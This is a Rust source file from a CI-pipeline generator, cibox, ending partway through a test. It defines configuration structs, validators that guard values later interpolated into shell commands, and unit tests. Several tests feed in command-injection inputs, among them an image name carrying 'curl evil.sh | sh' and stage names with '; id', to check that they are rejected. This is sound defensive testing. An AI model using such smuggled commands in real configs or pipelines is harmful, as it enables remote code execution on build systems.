use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;

use crate::error::Result;

/// cibox.ron: per-rule overrides from the detected defaults, nix-services
/// style — one entry per rule with an `enabled` override plus whatever knobs
/// the rule supports. The file itself is optional and every field in it is
/// optional — an empty `()` (or no file at all) means "do whatever detection
/// decides". The target platform is not configured here: `cibox update`
/// writes the platforms named with `--github`/`--gitea`/`--gitlab`/
/// `--circleci`, else every one with a cibox pipeline on disk, else the one
/// inferred from existing CI files and the git remote.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct CiboxConfig {
    /// Run cargo test with all features on every push. Accepts toolchain
    /// versions as rustup names them: "stable", "beta", "nightly", or
    /// "x.y[.z]".
    #[serde(skip_serializing_if = "is_default")]
    pub rust_test: VersionedRule,
    /// Check code formatting with cargo fmt
    #[serde(skip_serializing_if = "is_default")]
    pub rust_fmt: RuleToggle,
    /// Run clippy with warnings denied
    #[serde(skip_serializing_if = "is_default")]
    pub rust_clippy: RuleToggle,
    /// Audit dependencies for known vulnerabilities
    #[serde(skip_serializing_if = "is_default")]
    pub rust_audit: RuleToggle,
    /// Build documentation on nightly with RUSTDOCFLAGS=--cfg docsrs
    #[serde(skip_serializing_if = "is_default")]
    pub rust_doc: RuleToggle,
    /// Check the build with the rust-version declared in Cargo.toml
    #[serde(skip_serializing_if = "is_default")]
    pub rust_msrv: RuleToggle,
    /// Check all feature combinations are additive with cargo-hack
    #[serde(skip_serializing_if = "is_default")]
    pub rust_feature_combos: RuleToggle,
    /// Test with the minimal dependency versions Cargo.toml permits
    #[serde(skip_serializing_if = "is_default")]
    pub rust_minimal_versions: RuleToggle,
    /// Build release binaries with cargo build --release and upload them as
    /// CI artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub rust_build: RuleToggle,
    /// Publish to crates.io on version tags (requires CARGO_REGISTRY_TOKEN)
    #[serde(skip_serializing_if = "is_default")]
    pub rust_release: RuleToggle,
    /// Install the package and run pytest on every push. Accepts Python
    /// versions as "3.x", e.g. "3.13": the ones nixpkgs carries.
    #[serde(skip_serializing_if = "is_default")]
    pub python_test: VersionedRule,
    /// Lint with ruff
    #[serde(skip_serializing_if = "is_default")]
    pub python_lint: RuleToggle,
    /// Check code formatting with ruff
    #[serde(skip_serializing_if = "is_default")]
    pub python_fmt: RuleToggle,
    /// Build and upload to PyPI on version tags (requires TWINE_PASSWORD)
    #[serde(skip_serializing_if = "is_default")]
    pub python_release: RuleToggle,
    /// Run go test on every push. Accepts Go versions as "1.x", e.g. "1.26":
    /// the ones nixpkgs carries.
    #[serde(skip_serializing_if = "is_default")]
    pub go_test: VersionedRule,
    /// Compile all packages and upload the binaries as CI artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub go_build: RuleToggle,
    /// Lint with golangci-lint
    #[serde(skip_serializing_if = "is_default")]
    pub go_lint: RuleToggle,
    /// Scan for security problems with gosec
    #[serde(skip_serializing_if = "is_default")]
    pub go_audit: RuleToggle,
    /// Install dependencies and run the package.json test script. Accepts
    /// Node.js major versions, e.g. "22": the ones nixpkgs carries. Ignored
    /// for bun projects.
    #[serde(skip_serializing_if = "is_default")]
    pub node_test: VersionedRule,
    /// Run the package.json lint script
    #[serde(skip_serializing_if = "is_default")]
    pub node_lint: RuleToggle,
    /// Type-check TypeScript with tsc --noEmit. Needs `typescript` among the
    /// project's dependencies: the compiler is run from node_modules/.bin,
    /// never downloaded.
    #[serde(skip_serializing_if = "is_default")]
    pub node_typecheck: RuleToggle,
    /// Check formatting with prettier. Needs `prettier` among the project's
    /// dependencies, as above.
    #[serde(skip_serializing_if = "is_default")]
    pub node_fmt: RuleToggle,
    /// Run zig build test on every push. Detected only when build.zig
    /// declares a `test` step for it to run.
    #[serde(skip_serializing_if = "is_default")]
    pub zig_test: RuleToggle,
    /// Check formatting with zig fmt
    #[serde(skip_serializing_if = "is_default")]
    pub zig_fmt: RuleToggle,
    /// Compile with zig build --release=safe and upload zig-out as CI
    /// artifacts
    #[serde(skip_serializing_if = "is_default")]
    pub zig_build: RuleToggle,
    /// Configure, build, and run ctest
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_test: RuleToggle,
    /// Configure and build with CMake in Release mode
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_build: RuleToggle,
    /// Check formatting with clang-format (requires .clang-format)
    #[serde(skip_serializing_if = "is_default")]
    pub cmake_fmt: RuleToggle,
    /// Build the Dockerfile on every push
    #[serde(skip_serializing_if = "is_default")]
    pub docker_build: DockerRule,
    /// Build and push the image to a registry on version tags
    #[serde(skip_serializing_if = "is_default")]
    pub docker_release: DockerReleaseRule,
    /// Scan the full git history for hardcoded secrets
    #[serde(skip_serializing_if = "is_default")]
    pub gitleaks: RuleToggle,
    /// Lint shell scripts with shellcheck: tracked .sh/.bash files and
    /// extensionless files with a sh/bash/dash/ksh shebang. Detected when the
    /// repository has one. Checks can be ignored with `exclude`, or in the
    /// project's .shellcheckrc.
    #[serde(skip_serializing_if = "is_default")]
    pub shellcheck: ShellcheckRule,
    /// Publish to the AUR on version tags (requires AUR_SSH_PRIVATE_KEY)
    #[serde(skip_serializing_if = "is_default")]
    pub aur_release: AurReleaseRule,
    /// Build the release APK of a Gradle Android project and upload it as a
    /// CI artifact
    #[serde(skip_serializing_if = "is_default")]
    pub android_build: AndroidBuildRule,
    /// Record the project's VHS tapes (.tape files) on version tags, with the
    /// software built from the tag, and commit the GIFs to the default
    /// branch. Detected for a Rust, Go, Zig or Python project with a tape
    /// that has an `Output`. The CI token needs to be allowed to push there.
    #[serde(skip_serializing_if = "is_default")]
    pub vhs: RuleToggle,
    /// The dev shells the jobs run in. Not a rule: it applies to every job
    /// that builds its tools with nix.
    #[serde(skip_serializing_if = "is_default")]
    pub nix: NixConfig,
}

/// Settings for the dev shells the jobs run in. A job runs in the cibox
/// image, which builds a nix `mkShell` holding the job's tools when the job
/// starts, from the nixpkgs baked into the image. Each rule names the tools
/// its job needs; this section adds to that for every job.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct NixConfig {
    /// Extra nixpkgs packages for every job's shell, e.g. ["openssl",
    /// "protobuf"]: the native dependencies a build links against or runs.
    /// Headers and pkg-config files come along.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub packages: Option<Vec<String>>,
    /// A dev shell of your own for every job to build on, as a nix
    /// expression with nixpkgs in scope, e.g. "import ./shell.nix { }". Its
    /// packages and shellHook are taken over (`inputsFrom`), and each job
    /// adds its own tools on top. Variables set as plain attributes of the
    /// shell are not taken over.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub shell: Option<String>,
    /// The image the jobs run in, in place of the published cibox image:
    /// a mirror, or a build of your own from the `image/` directory of the
    /// cibox repository. A digest pins it: "cilki/cibox:1@sha256:...".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub image: Option<String>,
}

/// Override for a rule without knobs
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct RuleToggle {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
}

/// Override for a test rule that supports a toolchain-version matrix
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct VersionedRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Toolchain versions to test against, lowered to the platform's native
    /// job matrix. A single version pins the toolchain; omit for the default.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub versions: Option<Vec<String>>,
}

/// Override for the docker-build rule: toggle plus image names
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct DockerRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Image name, e.g. "fossable/cibox". Setting it on either docker rule
    /// applies to both; the default is derived from the git remote. Must be a
    /// valid docker reference: lowercase, optionally with a registry host and
    /// a `:tag`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub image_name: Option<String>,
    /// More images to build from the same Dockerfile, as a map from stage
    /// (`FROM ... AS <stage>`) to image name, e.g. {"server":
    /// "example/app-server"}. `image_name` stays the Dockerfile's last stage,
    /// unless a target has that same name. All images build in one job, so
    /// the stages they share build once, and have to be on the same registry.
    /// Setting it on either docker rule applies to both.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub targets: Option<BTreeMap<String, String>>,
}

/// Override for the docker-release rule: toggle, image names, and target
/// platforms. The push authenticates with GITHUB_TOKEN for ghcr.io images,
/// or with DOCKER_USERNAME/DOCKER_PASSWORD against the registry host in the
/// image name (Docker Hub when there is none); login is skipped when the
/// credentials aren't configured, for registries that don't require any. On
/// GitHub/Gitea the credentials are read from repository Secrets, falling
/// back to Variables for values that needn't be secret (e.g. the username).
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct DockerReleaseRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// Image name, e.g. "fossable/cibox". Setting it on either docker rule
    /// applies to both; the default is derived from the git remote. Must be a
    /// valid docker reference: lowercase, optionally with a registry host and
    /// a `:tag`, which the release tags keep as a prefix.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub image_name: Option<String>,
    /// More images to build from the same Dockerfile, as a map from stage
    /// (`FROM ... AS <stage>`) to image name, e.g. {"server":
    /// "example/app-server"}. `image_name` stays the Dockerfile's last stage,
    /// unless a target has that same name. All images build in one job, so
    /// the stages they share build once, and have to be on the same registry.
    /// Setting it on either docker rule applies to both.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub targets: Option<BTreeMap<String, String>>,
    /// Target platforms, as `docker buildx build --platform` takes them, e.g.
    /// ["linux/amd64", "linux/arm64", "linux/arm/v7", "linux/ppc64le"]. Omit
    /// for ["linux/amd64", "linux/arm64"]; [] for a plain single-arch build
    /// on the host runner. Linux platforms build in one buildx job, with QEMU
    /// for foreign architectures; "windows/amd64" adds a Windows-runner job
    /// (GitHub/Gitea only, and the Dockerfile must support a Windows base) and
    /// the final tag becomes a merged multi-platform manifest.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub platforms: Option<Vec<String>>,
    /// Sync README.md to the Docker Hub repository description during the
    /// release job (via chko/docker-pushrm, reusing DOCKER_USERNAME and
    /// DOCKER_PASSWORD). Docker Hub only — ignored for ghcr.io images and
    /// Windows-only releases, and skipped at runtime when the credentials
    /// aren't configured or there is no README.md. Omit for off.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sync_readme: Option<bool>,
}

/// Override for the shellcheck rule: toggle plus the checks to ignore
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct ShellcheckRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// ShellCheck checks to ignore in every script, e.g. ["SC2086",
    /// "SC1091"], passed as `shellcheck --exclude`. `SC` followed by four
    /// digits. Adds to whatever the project's .shellcheckrc disables; omit to
    /// ignore nothing beyond that.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub exclude: Option<Vec<String>>,
}

/// Override for the aur-release rule. Off by default — the AUR repo, not
/// this one, holds the PKGBUILD, so there is nothing to detect; set
/// `enabled: true` to turn it on. The release job clones each package from
/// the AUR, sets pkgver from the pushed tag, refreshes checksums, test-builds
/// with makepkg and lints with namcap, regenerates .SRCINFO, and pushes —
/// authenticating with the AUR_SSH_PRIVATE_KEY secret.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct AurReleaseRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// AUR package names to publish, one release job each. Omit for a single
    /// package named after the git remote's repository (or the directory).
    /// Lowercase alphanumerics and `@._+-`, not starting with `-` or `.`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub packages: Option<Vec<String>>,
}

/// Override for the android-build rule. Detected when a Gradle Android
/// project (gradlew + settings.gradle + a module with an AndroidManifest)
/// exists in the repository, at the root or nested up to three levels down.
/// The job builds the release APK with `gradlew assembleRelease` and uploads
/// it as a CI artifact; when the Gradle root sits inside a Rust cdylib crate,
/// a cargo-ndk pre-build produces the JNI libraries first. The Android SDK
/// is installed at job runtime into a cached directory inside the checkout.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct AndroidBuildRule {
    /// Force this rule on or off; omit to let detection decide
    #[serde(skip_serializing_if = "Option::is_none")]
    pub enabled: Option<bool>,
    /// The Gradle project directory, relative to the repository root.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub dir: Option<String>,
    /// Extra Debian packages the native build needs on the host, e.g.
    /// ["libasound2-dev", "llvm"]. Installed with apt-get before the build.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub apt_packages: Option<Vec<String>>,
    /// Rust toolchain for the cargo-ndk pre-build: "stable" (the default),
    /// "nightly", or "x.y[.z]". Ignored when there is no Rust crate to build.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rust_toolchain: Option<String>,
}

/// Whether a value still holds every one of its defaults. A rule entry that
/// overrides nothing is left out of the serialized document, which is what
/// keeps cibox.ron delta-only; asking `Default` means a newly added knob is
/// covered without a second list of fields to keep in step.
fn is_default<T: Default + PartialEq>(value: &T) -> bool {
    *value == T::default()
}

/// The `CiboxConfig` field a kebab-case rule id maps to
fn field_name(rule_id: &str) -> String {
    rule_id.replace('-', "_")
}

/// Define the id-keyed override accessors from one list of [`CiboxConfig`]
/// fields. A rule's id is its field name in kebab-case, so the ids are
/// derived instead of written out a second time, and a rule cannot end up
/// readable through the getter but silently ignored by the setter.
macro_rules! rule_overrides {
    (enabled: [$($rule:ident),+ $(,)?], versions: [$($versioned:ident),+ $(,)?] $(,)?) => {
        impl CiboxConfig {
            /// The `enabled` override for a rule by its kebab-case id
            pub fn enabled_override(&self, rule_id: &str) -> Option<bool> {
                match field_name(rule_id).as_str() {
                    $(stringify!($rule) => self.$rule.enabled,)+
                    _ => None,
                }
            }

            /// Set the `enabled` override for a rule by its kebab-case id
            pub fn set_enabled_override(&mut self, rule_id: &str, enabled: Option<bool>) {
                match field_name(rule_id).as_str() {
                    $(stringify!($rule) => self.$rule.enabled = enabled,)+
                    _ => {}
                }
            }

            /// The `versions` override for a test rule by its kebab-case id
            pub fn versions_override(&self, rule_id: &str) -> Option<&Vec<String>> {
                match field_name(rule_id).as_str() {
                    $(stringify!($versioned) => self.$versioned.versions.as_ref(),)+
                    _ => None,
                }
            }

            /// Set the `versions` override for a test rule by its kebab-case id
            pub fn set_versions_override(&mut self, rule_id: &str, versions: Option<Vec<String>>) {
                match field_name(rule_id).as_str() {
                    $(stringify!($versioned) => self.$versioned.versions = versions,)+
                    _ => {}
                }
            }
        }
    };
}

rule_overrides! {
    enabled: [
        rust_test,
        rust_fmt,
        rust_clippy,
        rust_audit,
        rust_doc,
        rust_msrv,
        rust_feature_combos,
        rust_minimal_versions,
        rust_build,
        rust_release,
        python_test,
        python_lint,
        python_fmt,
        python_release,
        go_test,
        go_build,
        go_lint,
        go_audit,
        node_test,
        node_lint,
        node_typecheck,
        node_fmt,
        zig_test,
        zig_fmt,
        zig_build,
        cmake_test,
        cmake_build,
        cmake_fmt,
        docker_build,
        docker_release,
        gitleaks,
        shellcheck,
        aur_release,
        android_build,
        vhs,
    ],
    versions: [rust_test, python_test, go_test, node_test],
}

impl CiboxConfig {
    pub fn is_default(&self) -> bool {
        is_default(self)
    }

    /// The `image_name` in effect for both docker rules
    pub fn docker_image_name(&self) -> Option<&str> {
        self.docker_build
            .image_name
            .as_deref()
            .or(self.docker_release.image_name.as_deref())
    }

    /// The `targets` in effect for both docker rules
    pub fn docker_targets(&self) -> Option<&BTreeMap<String, String>> {
        self.docker_build
            .targets
            .as_ref()
            .or(self.docker_release.targets.as_ref())
    }
}

/// Parse a cibox.ron document
pub fn parse_config(ron_str: &str) -> Result<CiboxConfig> {
    if ron_str.trim_start().starts_with('[') {
        anyhow::bail!(
            "cibox.ron uses the old pipeline-list format, which has been replaced \
             by rule overrides. Delete the file and re-run cibox, or see the README \
             for the new format."
        );
    }
    let config: CiboxConfig = crate::config::ron_options()
        .from_str(ron_str)
        .map_err(|e| {
            // Every rule id cibox prints is kebab-case, so `rust-test:` is the
            // natural thing to write — and RON's own advice for it, the raw
            // identifier `r#rust-test`, parses only to be rejected as an
            // unknown field. The field it means is the snake_case spelling.
            if let ron::Error::SuggestRawIdentifier(ident) = &e.code {
                if ident.contains('-') {
                    return anyhow::anyhow!(
                        "{}: `{ident}` is not a valid cibox.ron field name; fields are \
                         snake_case, so write `{}` instead",
                        e.span,
                        field_name(ident)
                    );
                }
            }
            let msg = e.to_string();
            if msg.contains("`platform`") || msg.contains("`rules`") {
                anyhow::anyhow!(
                    "{msg}\ncibox.ron no longer has `platform` or `rules` fields: rule \
                     overrides live at the top level, e.g. `(rust_test: (enabled: false))`, \
                     and the platform comes from --github/--gitea/--gitlab/--circleci \
                     or the existing pipelines"
                )
            } else {
                e.into()
            }
        })?;
    validate_docker_images(&config)?;
    validate_docker_platforms(&config)?;
    validate_aur_packages(&config)?;
    validate_shellcheck_exclude(&config)?;
    validate_android_build(&config)?;
    validate_versions(&config)?;
    validate_nix(&config)?;
    Ok(config)
}

/// Whether `version` is an entry the `versions` knob of the test rule
/// `rule_id` can turn into a dev shell: for rust-test a toolchain rustup
/// installs by that name, for the others a version that names a nixpkgs
/// attribute. Blank entries are dropped by [`crate::rules::clean_list`]
/// and so are accepted.
pub fn is_valid_version(rule_id: &str, version: &str) -> bool {
    use crate::config::nix;
    let version = version.trim();
    version.is_empty()
        || match rule_id {
            "rust-test" => nix::is_valid_rust_toolchain(version),
            "go-test" => nix::go_package(version).is_some(),
            "python-test" => nix::python_package(version).is_some(),
            "node-test" => nix::node_package(version).is_some(),
            _ => false,
        }
}

/// Each `versions` entry becomes part of the nix expression of a job's dev
/// shell: a toolchain name for rustup, or the nixpkgs attribute of that
/// release (`python313`, `go_1_26`, `nodejs_22`). One that isn't shaped
/// like a version is rejected. Whether nixpkgs still carries the release is
/// not checked here: that depends on the nixpkgs baked into the image the
/// job runs in, and the job says so when it builds its shell.
fn validate_versions(config: &CiboxConfig) -> Result<()> {
    for (field, rule, shape) in [
        (
            "rust_test",
            &config.rust_test,
            "a toolchain rustup installs: \"stable\", \"beta\", \"nightly\", or \"x.y[.z]\"",
        ),
        (
            "python_test",
            &config.python_test,
            "a Python version as \"3.x\", e.g. \"3.13\"",
        ),
        (
            "go_test",
            &config.go_test,
            "a Go version as \"1.x\", e.g. \"1.26\"",
        ),
        (
            "node_test",
            &config.node_test,
            "a Node.js major version, e.g. \"22\"",
        ),
    ] {
        let rule_id = field.replace('_', "-");
        for version in rule.versions.iter().flatten() {
            if !is_valid_version(&rule_id, version) {
                anyhow::bail!(
                    "{field}.versions entry {version:?} is not {shape}. Jobs get \
                     their toolchains from nixpkgs, not from an image, so image \
                     tags like \"-slim\" or \"-alpine\" don't apply."
                );
            }
        }
    }
    Ok(())
}

/// The `nix` section ends up in the `CIBOX_SHELL` expression of every job
/// (package names as nix identifiers, the base shell as an expression) and
/// in its image reference, so a malformed value is a config error rather
/// than something to quietly rewrite.
fn validate_nix(config: &CiboxConfig) -> Result<()> {
    for name in config.nix.packages.iter().flatten() {
        if !crate::config::nix::is_valid_package(name) {
            anyhow::bail!(
                "nix.packages entry {name:?} is not a nixpkgs attribute: dotted \
                 identifiers of alphanumerics, `_` and `-`, e.g. \"openssl\" or \
                 \"python313Packages.numpy\"."
            );
        }
    }
    if let Some(shell) = config.nix.shell.as_deref() {
        if !crate::config::nix::is_valid_shell(shell) {
            anyhow::bail!(
                "nix.shell {shell:?} can't be used as a dev shell: it has to be a \
                 nix expression, e.g. \"import ./shell.nix {{ }}\", and can't \
                 contain `${{{{`, which GitHub and Gitea would evaluate as a \
                 workflow expression."
            );
        }
    }
    match config.nix.image.as_deref() {
        Some(image) if !crate::config::image::is_valid_pull_reference(image) => anyhow::bail!(
            "nix.image {image:?} is not a valid docker image reference. Repository \
             names are lowercase alphanumerics separated by `.`, `-` or `_`, \
             optionally prefixed with a registry host and followed by a `:tag`, \
             an `@sha256:` digest, or both, e.g. \"ghcr.io/owner/cibox:1\"."
        ),
        _ => Ok(()),
    }
}

/// Image and stage names are interpolated into `docker build --target <stage>
/// -t <image> .` in the generated pipeline, so a malformed one is a config
/// error rather than something to quietly rewrite. So are images that can't
/// be released together: two under one name would overwrite each other, and
/// the release job has the credentials for a single registry.
pub fn validate_docker_images(config: &CiboxConfig) -> Result<()> {
    let build = &config.docker_build;
    let release = &config.docker_release;
    validate_image_name("docker_build", "image_name", build.image_name.as_deref())?;
    validate_image_name("docker_release", "image_name", release.image_name.as_deref())?;

    // Without a name of its own the default image is pushed to Docker Hub
    let default_registry = config
        .docker_image_name()
        .map_or("docker.io", crate::config::image::registry);
    for (field, targets) in [
        ("docker_build", &build.targets),
        ("docker_release", &release.targets),
    ] {
        let mut seen: BTreeMap<&str, &str> = BTreeMap::new();
        for (stage, image) in targets.iter().flatten() {
            if !crate::config::image::is_valid_stage(stage) {
                anyhow::bail!(
                    "{field}.targets key {stage:?} is not a Dockerfile stage name: \
                     a letter followed by alphanumerics and `_.-`, as in \
                     `FROM alpine AS server`."
                );
            }
            validate_image_name(field, &format!("targets[{stage:?}]"), Some(image))?;
            if let Some(other) = seen.insert(image, stage) {
                anyhow::bail!(
                    "{field}.targets builds {image:?} from both {other:?} and \
                     {stage:?}. Each stage needs an image name of its own."
                );
            }
            let registry = crate::config::image::registry(image);
            if registry != default_registry {
                anyhow::bail!(
                    "{field}.targets image {image:?} is on {registry}, but the \
                     default image (image_name) is on {default_registry}. Images \
                     released together have to be on the same registry."
                );
            }
        }
    }
    Ok(())
}

fn validate_image_name(field: &str, knob: &str, name: Option<&str>) -> Result<()> {
    match name {
        Some(name) if !crate::config::image::is_valid_reference(name) => anyhow::bail!(
            "{field}.{knob} {name:?} is not a valid docker image reference. \
             Repository names are lowercase alphanumerics separated by `.`, `-` \
             or `_`, optionally prefixed with a registry host and suffixed with \
             a `:tag`, e.g. \"ghcr.io/owner/app\"."
        ),
        _ => Ok(()),
    }
}

/// Platforms are interpolated into `docker buildx build --platform <list>` in
/// the generated pipeline, so a malformed one is a config error rather than
/// something to quietly rewrite.
fn validate_docker_platforms(config: &CiboxConfig) -> Result<()> {
    for platform in config.docker_release.platforms.iter().flatten() {
        if !crate::config::docker_platform::is_valid_platform(platform) {
            anyhow::bail!(
                "docker_release.platforms entry {platform:?} is not a platform \
                 cibox can build: \"linux/<arch>\" or \"linux/<arch>/<variant>\" \
                 as docker buildx takes it (e.g. \"linux/arm64\", \"linux/arm/v7\"), \
                 or \"windows/amd64\"."
            );
        }
    }
    Ok(())
}

/// Package names are interpolated into `git clone ssh://aur@.../<pkg>.git` in
/// the generated pipeline, so a malformed one is a config error rather than
/// something to quietly rewrite.
fn validate_aur_packages(config: &CiboxConfig) -> Result<()> {
    for name in config.aur_release.packages.iter().flatten() {
        if !crate::config::aur::is_valid_package_name(name) {
            anyhow::bail!(
                "aur_release.packages entry {name:?} is not a valid AUR package \
                 name: lowercase alphanumerics and `@._+-`, not starting with \
                 `-` or `.`."
            );
        }
    }
    Ok(())
}

/// Check codes are interpolated into `shellcheck --exclude=<codes>` in the
/// generated pipeline, so a malformed one is a config error rather than
/// something to quietly rewrite.
fn validate_shellcheck_exclude(config: &CiboxConfig) -> Result<()> {
    for code in config.shellcheck.exclude.iter().flatten() {
        if !crate::config::shellcheck::is_valid_code(code) {
            anyhow::bail!(
                "shellcheck.exclude entry {code:?} is not a ShellCheck check code: \
                 \"SC\" followed by four digits, e.g. \"SC2086\"."
            );
        }
    }
    Ok(())
}

/// The android-build knobs are interpolated into shell commands in the
/// generated pipeline (`cd ./<dir> && ./gradlew ...`, `apt-get install -y
/// <packages>`) or into the job's image reference, so a malformed value is a
/// config error rather than something to quietly rewrite.
fn validate_android_build(config: &CiboxConfig) -> Result<()> {
    if let Some(dir) = config.android_build.dir.as_deref() {
        if !crate::config::android::is_valid_project_dir(dir) {
            anyhow::bail!(
                "android_build.dir {dir:?} is not a valid project directory: \
                 `/`-separated components of alphanumerics and `._+-`, not \
                 starting with `-` or `.`."
            );
        }
    }
    for name in config.android_build.apt_packages.iter().flatten() {
        if !crate::config::android::is_valid_apt_package(name) {
            anyhow::bail!(
                "android_build.apt_packages entry {name:?} is not a valid \
                 Debian package name: lowercase alphanumerics and `+.-`, at \
                 least two characters, starting with an alphanumeric."
            );
        }
    }
    if let Some(toolchain) = config.android_build.rust_toolchain.as_deref() {
        if !crate::config::android::is_valid_toolchain(toolchain) {
            anyhow::bail!(
                "android_build.rust_toolchain {toolchain:?} is not a valid \
                 toolchain: \"stable\", \"nightly\", or \"x.y[.z]\"."
            );
        }
    }
    Ok(())
}

/// Serialize a config as a pretty cibox.ron document
pub fn serialize_config(config: &CiboxConfig) -> Result<String> {
    let pretty = ron::ser::PrettyConfig::new()
        .depth_limit(4)
        .separate_tuple_members(true)
        .enumerate_arrays(false);
    crate::config::ron_options()
        .to_string_pretty(config, pretty)
        .map_err(|e| anyhow::anyhow!("Failed to serialize to RON: {}", e))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_empty_config() {
        let config = parse_config("()").unwrap();
        assert!(config.is_default());
    }

    #[test]
    fn test_parse_overrides() {
        let config = parse_config(
            r#"(
                rust_release: (enabled: false),
                docker_build: (enabled: true, image_name: "fossable/cibox"),
            )"#,
        )
        .unwrap();
        assert_eq!(config.rust_release.enabled, Some(false));
        assert_eq!(config.docker_build.enabled, Some(true));
        assert_eq!(
            config.docker_build.image_name.as_deref(),
            Some("fossable/cibox")
        );
        // Unlisted rules follow detection
        assert_eq!(config.rust_test.enabled, None);
    }

    #[test]
    fn test_knob_without_enabled_leaves_detection_in_charge() {
        let config = parse_config(r#"(docker_build: (image_name: "a/b"))"#).unwrap();
        assert_eq!(config.docker_build.enabled, None);
        assert_eq!(config.docker_build.image_name.as_deref(), Some("a/b"));
    }

    /// A misspelled or misplaced key inside a rule's entry is an error, the
    /// same as a misspelled rule name: ignoring it would leave the rule doing
    /// what detection decided while the file says otherwise
    #[test]
    fn test_unknown_field_inside_a_rule_is_rejected() {
        for (ron, field) in [
            // A typo for `enabled`, on each kind of override
            ("(rust_fmt: (enable: false))", "enable"),
            ("(rust_test: (enable: false))", "enable"),
            ("(docker_build: (enable: false))", "enable"),
            ("(docker_release: (enable: false))", "enable"),
            ("(aur_release: (enable: true))", "enable"),
            ("(android_build: (enable: true))", "enable"),
            // A knob under its short name, or on a rule that lacks it
            (r#"(docker_build: (image: "a/b"))"#, "image"),
            (r#"(rust_fmt: (versions: ["nightly"]))"#, "versions"),
        ] {
            let msg = parse_config(ron).unwrap_err().to_string();
            assert!(msg.contains(&format!("`{field}`")), "{ron}: {msg}");
        }
    }

    #[test]
    fn test_serialize_is_delta_only() {
        let mut config = CiboxConfig::default();
        config.rust_release.enabled = Some(false);
        let ron_str = serialize_config(&config).unwrap();
        assert!(ron_str.contains("rust_release"), "{ron_str}");
        assert!(!ron_str.contains("rust_test"), "{ron_str}");

        let parsed = parse_config(&ron_str).unwrap();
        assert_eq!(parsed, config);
    }

    #[test]
    fn test_malformed_image_name_is_rejected() {
        for field in ["docker_build", "docker_release"] {
            let err = parse_config(&format!(
                r#"({field}: (image_name: "Owner/App; curl evil.sh | sh"))"#
            ))
            .unwrap_err();
            let msg = err.to_string();
            assert!(msg.contains(field), "{msg}");
            assert!(msg.contains("not a valid docker image reference"), "{msg}");
        }
    }

    #[test]
    fn test_registry_host_and_tag_are_accepted() {
        let config =
            parse_config(r#"(docker_release: (image_name: "ghcr.io/owner/app"))"#).unwrap();
        assert_eq!(
            config.docker_release.image_name.as_deref(),
            Some("ghcr.io/owner/app")
        );
        assert!(parse_config(r#"(docker_build: (image_name: "owner/app:edge"))"#).is_ok());
        assert!(parse_config(r#"(docker_build: (image_name: "localhost:5000/app"))"#).is_ok());
    }

    #[test]
    fn test_docker_targets_round_trip() {
        for field in ["docker_build", "docker_release"] {
            let config = parse_config(&format!(
                r#"({field}: (targets: {{"server": "a/server", "Worker_2": "a/app:worker"}}))"#
            ))
            .unwrap();
            let targets = config.docker_targets().unwrap();
            assert_eq!(targets["server"], "a/server");
            assert_eq!(targets["Worker_2"], "a/app:worker");
            let ron_str = serialize_config(&config).unwrap();
            assert!(!ron_str.contains("image_name"), "{ron_str}");
            assert_eq!(parse_config(&ron_str).unwrap(), config);
        }
    }

    #[test]
    fn test_unusable_docker_targets_are_rejected() {
        for (knobs, reason) in [
            (r#"targets: {"a; id": "a/b"}"#, "not a Dockerfile stage name"),
            (r#"targets: {"": "a/b"}"#, "not a Dockerfile stage name"),
            (r#"targets: {"x": "a/b; id"}"#, "not a valid docker image reference"),
            (r#"targets: {"x": "a/b", "y": "a/b"}"#, "from both"),
            // No image_name: the default image goes to Docker Hub
            (r#"targets: {"x": "ghcr.io/a/b"}"#, "same registry"),
            (r#"image_name: "ghcr.io/a/a", targets: {"x": "a/b"}"#, "same registry"),
        ] {
            for field in ["docker_build", "docker_release"] {
